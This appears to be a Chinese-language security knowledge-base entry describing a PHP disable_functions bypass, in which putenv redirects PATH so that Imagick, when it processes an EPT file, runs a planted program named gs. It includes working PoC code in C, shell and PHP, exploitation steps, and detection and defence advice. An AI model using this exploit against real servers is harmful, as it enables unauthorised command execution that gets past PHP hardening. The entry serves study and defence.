---
id: web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack
title: PHP disable_functions 绕过：putenv 覆盖 PATH 后 Imagick 处理 EPT 按 PATH 找到同名恶意程序 gs，取代 Ghostscript 执行命令
type: scenario
domain: web
path: web/php/rce
technique: imagick-ept-putenv-path-hijack-gs-binary
tags:
- php
- rce
- disable-functions
- putenv
- path-hijack
- imagick
- imagemagick
- ghostscript
- ept
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:47:02+08:00'
  notes: 已对照原文全文与六张图片核对：putenv 覆盖 PATH、恶意程序命名 gs 且 main 里 unsetenv(PATH)+system(getenv(CMD))、chmod 0777、Imagick 处理 EPT 触发 gs 均与原文一致；disable_functions 列表确无 chmod
url: /docs/web/php/rce/web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack/
draft: false
kb_aliases:
- putenv PATH 劫持
- PATH 覆盖 gs
- Imagick PATH 劫持
- disable_functions PATH 绕过
- gs 同名恶意程序
- ImageMagick 外部命令 PATH
- putenv PATH disable_functions
---

## 一句话结论

`putenv` 未被禁用时，可用 `putenv('PATH=/tmp/<dir>')` 把命令搜索路径改成攻击者可控目录，再在目录里放一个同名的可执行文件 `gs`（ImageMagick 处理 EPT 时会执行的外部程序）；`new Imagick('1.ept')` 触发 ImageMagick 按 PATH 找到并执行攻击者的 `gs`，其 `main()` 里 `system(getenv("CMD"))` 即可在 disable_functions 下执行命令。

## 原理

- Linux 执行命令的实质是执行可执行文件，系统按 `PATH` 环境变量依次查找同名可执行文件。
- ImageMagick 处理某些格式时通过执行外部程序完成（delegate），例如 EPT 依赖 Ghostscript（`gs`）；它调用 `gs` 时用的是命令名，由 PATH 解析。
- 用 `putenv` 把 `PATH` 覆盖为攻击者目录（如 `/tmp/<dir>`），把编译好的恶意程序命名为 `gs` 放进去并 `chmod 0777`；之后 `new Imagick('<dir>/1.ept')` 时 ImageMagick 调起的 `gs` 就是攻击者的程序。
- 恶意程序是普通 C 程序：`unsetenv("PATH"); system(getenv("CMD"));`——运行它的是独立子进程，`system()` 不受 PHP `disable_functions` 约束。
- 与 LD_PRELOAD 方案对比：不依赖目标已装 Ghostscript、不依赖 glibc 符号劫持与 libc 版本兼容，只要 ImageMagick 会 exec 外部命令且 PATH 可控即可；但需要写入并 `chmod` 可执行文件（open_basedir 内且目录不能 noexec）。
- EPT 的选择原因与其它解法一致：ImageMagick `policy.xml` 禁了 PS/EPI/PDF/XPS，EPT 仍可触发外部 gs 处理。

## 触发条件

- 已有 PHP 代码执行；`putenv` 未被禁用，`chmod` 未被禁用（原文 disable_functions 列表中无 chmod）。
- php-imagick 已装，ImageMagick 处理 EPT 时走外部命令（delegate）；policy.xml 允许 EPT。
- open_basedir 允许的目录可写且允许执行（非 noexec），能把恶意程序写入并 chmod 0777。
- 目标为 Linux，`PATH` 未被其它机制固定。

## 利用步骤

1. 写恶意 C 程序 `gs`，编译成 ELF 可执行文件并写入 `/tmp/<dir>/gs`。
2. `chmod('/tmp/<dir>/gs', '0777')`。
3. `putenv('PATH=/tmp/<dir>'); putenv('CMD=/readflag > /tmp/<dir>/flag.txt');`
4. `new Imagick('/tmp/<dir>/1.ept');` 触发 ImageMagick 调 gs → 执行恶意程序。
5. 读 flag.txt。

## PoC

```c
#include <stdlib.h>
#include <string.h>
int main() {
    unsetenv("PATH");
    const char* cmd = getenv("CMD");
    system(cmd);
    return 0;
}
```

```bash
gcc -o gs gs.c        # 输出文件必须叫 gs
convert 1.png ept:1.ept
```

```php
putenv('PATH=/tmp/<dir>');
putenv('CMD=/readflag > /tmp/<dir>/flag.txt');
chmod('/tmp/<dir>/gs', '0777');
$img = new Imagick('/tmp/<dir>/1.ept');
```

原文未在本库环境复跑。

## 变体与关联

- 同一触发点其他 putenv 用法：[[web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush]]（LD_PRELOAD 劫持 gs 的 fflush）、[[web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce]]（MAGICK_CONFIGURE_PATH 自定义 delegates.xml）。
- 同类 PATH 劫持（不同上下文）：[[pentest-privilege-escalation-cron-path-hijack]]、[[web-php-rce-iconv-gconv-path-disable-functions-bypass]]（gconv 模块路径）。
- 边界：`putenv`/`chmod` 被禁、目录 noexec、ImageMagick 用绝对路径调用外部程序、policy 禁 EPT 时失效。

## 检测与防御

- 禁用 `putenv`；open_basedir 目录与 `/tmp` 用 noexec 挂载；ImageMagick policy 禁 delegate/EPT。
- 检测：PHP 进程派生出的子进程名为 `gs` 但路径在 /tmp 等异常目录；`PATH` 环境变量被改为可写目录；tmp 出现可执行 ELF。
